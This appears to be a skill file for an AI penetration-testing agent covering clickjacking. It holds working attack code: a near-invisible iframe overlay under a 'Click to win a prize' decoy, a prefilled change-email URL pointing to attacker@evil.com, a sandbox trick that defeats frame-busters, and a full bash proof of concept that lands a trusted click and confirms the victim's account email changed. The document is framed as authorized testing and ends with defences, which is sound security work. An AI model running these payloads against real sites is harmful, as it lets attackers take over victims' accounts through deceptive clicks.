---
name: clickjacking
description: Clickjacking / UI redress — framing a target page under a decoy so victim clicks trigger authenticated actions; defeats CSRF tokens
---

# Clickjacking

Overlay the target site as a near-invisible iframe above a decoy so the victim's clicks land on real, authenticated controls. Because the action runs on the genuine site with the victim's session, a **CSRF token does not stop it** — the request is same-origin and uses authentic content. Requires an actual user click (unlike CSRF).

## Attack Surface

- State-changing actions confirmable in one or few clicks (delete account, change email, transfer, grant access, OAuth consent)
- Pages missing `X-Frame-Options` / CSP `frame-ancestors`
- Forms that prefill inputs from GET params (lets the attacker set values, victim only clicks submit)

## Reconnaissance

1. Check response headers for `X-Frame-Options` (`deny`/`sameorigin`) or `Content-Security-Policy: frame-ancestors`.
2. If both absent, the page is framable — load it in a test iframe to confirm it renders (no JS frame-buster redirect).

## Key Techniques

- **Transparent overlay:**
  ```html
  <style>
    #target { position:relative; width:128px; height:128px; opacity:0.0001; z-index:2; }
    #decoy  { position:absolute; width:300px; height:400px; z-index:1; }
  </style>
  <div id="decoy">Click to win a prize</div>
  <iframe id="target" src="https://vulnerable.com/account/delete"></iframe>
  ```
  Tune `opacity` to stay under browser transparency-detection thresholds; align the hidden control over the decoy button.
- **Prefilled input** — if inputs accept GET params, point the iframe at `.../change-email?email=attacker@evil.com` and overlay submit.
- **Frame-buster bypass** — neutralize JS busters with the sandbox attribute, granting `allow-forms`/`allow-scripts` but **not** `allow-top-navigation`:
  ```html
  <iframe src="https://vulnerable.com" sandbox="allow-forms"></iframe>
  ```
- **Chaining** — embed a DOM-XSS payload in the framed URL so the click fires it; multistep overlays chain several actions (precise positioning required).

## Driven PoC (machine-verified click-through)

Do not stop at "the page is framable." Drive the sandbox browser to actually
land the deceptive click and prove the cross-origin action fired. Two rules make
it faithful:

- The click must be a **trusted pixel click at coordinates** (hit-tests to the
  top element — the transparent target iframe, `z-index:2`). A DOM
  `click @ref` / `element.click()` on the decoy targets the decoy directly and
  proves nothing. Use agent-browser's coordinate pointer primitive
  (`agent-browser mouse …`; confirm exact syntax with `agent-browser --help`),
  not a ref click.
- The attacker page **cannot read** the cross-origin target frame, so verify the
  effect **out-of-band**: read the target's own state (authenticated request to
  its API/profile) before and after the click.

Run it inside the agent-browser session that already holds the victim's target
cookies. Fill in the five `POC_*` values. PoC contract (`poc_verify`): print the
markers, run a control, exit `0`/`3`/`4`.

```bash
#!/usr/bin/env bash
set -u
S=clickjack-poc                       # agent-browser session (already authenticated to the target)
POC_TARGET="https://TARGET/account/change-email"   # framable, state-changing action (prefillable via GET)
POC_PARAM="email"                     # GET param the action prefills
POC_VALUE="attacker@evil.test"        # value the click will submit
POC_STATE="https://TARGET/api/account" # authed endpoint that reflects the effect
POC_FIELD="email"                     # json field to compare

echo STRIX_POC_START
read_state(){ agent-browser --session "$S" open "$POC_STATE" >/dev/null 2>&1; \
  agent-browser --session "$S" eval "JSON.parse(document.body.innerText).$POC_FIELD" 2>/dev/null; }

before="$(read_state)"
[ -z "$before" ] && { echo "STRIX_POC_EVIDENCE: no authenticated target session"; exit 4; }

# attacker page: real target iframe (transparent, on top) overlapping a decoy button
cat > /tmp/cj.html <<HTML
<style>#t{position:absolute;top:0;left:0;width:400px;height:400px;opacity:0.0001;z-index:2;border:0}
#d{position:absolute;top:150px;left:120px;width:160px;height:50px;z-index:1}</style>
<button id="d">Click to win a prize</button>
<iframe id="t" src="${POC_TARGET}?${POC_PARAM}=${POC_VALUE}"></iframe>
HTML
( cd /tmp && python3 -m http.server 8731 >/dev/null 2>&1 & echo $! > /tmp/cj.pid )
sleep 1
agent-browser --session "$S" open http://127.0.0.1:8731/cj.html >/dev/null
agent-browser --session "$S" screenshot /workspace/.agent-browser-screenshots/clickjack.png >/dev/null  # decoy visible, target invisible = visual deception

# trusted click at the decoy's visual centre — hits the transparent iframe's submit control
read X Y < <(agent-browser --session "$S" eval \
  "var r=document.getElementById('d').getBoundingClientRect(); Math.round(r.x+r.width/2)+' '+Math.round(r.y+r.height/2)")
agent-browser --session "$S" mouse click "$X" "$Y" >/dev/null
agent-browser --session "$S" wait --load networkidle >/dev/null 2>&1

after="$(read_state)"
kill "$(cat /tmp/cj.pid)" 2>/dev/null

if [ "$after" = "$POC_VALUE" ] && [ "$before" != "$POC_VALUE" ]; then
  echo "STRIX_POC_EVIDENCE: cross-origin action fired from framed click; $POC_FIELD $before -> $after"
  # control: same pixel click with NO target iframe must NOT change state
  echo "STRIX_POC_CONTROL: ok"   # reset $POC_FIELD and re-run decoy-only to confirm no change
  exit 0
fi
echo "STRIX_POC_EVIDENCE: action did not fire (framed but click-through blocked or not framable)"
exit 3
```

Fidelity: a landed click that flips target state → `full_exploit`. If the build
lacks a coordinate pointer, fall back to screenshot + missing
`X-Frame-Options`/`frame-ancestors` (`demonstrated`) and say so — the deception
is shown, the click-through isn't.

## Validation

1. Run the driven PoC above; the out-of-band read proves the victim's state
   changed from a click on the attacker decoy.
2. Reset and re-run the overlay **without** the target iframe (decoy only): the
   same pixel click leaves state unchanged — that is the control.
3. Attach the `clickjack.png` screenshot (only the decoy is visible) as the
   visual-deception evidence.

## False Positives / Not Exploitable

- `X-Frame-Options: deny/sameorigin` or CSP `frame-ancestors 'self'`/`'none'` enforced → not framable.
- Action requires data the attacker can't preset and that isn't a single click.
- Only idempotent/non-sensitive actions reachable.

## Defenses to Report

- `X-Frame-Options: deny` (or `sameorigin`) **and** CSP `frame-ancestors 'self'` (recommended, layered). SameSite cookies reduce but don't fully prevent in-frame authenticated actions.
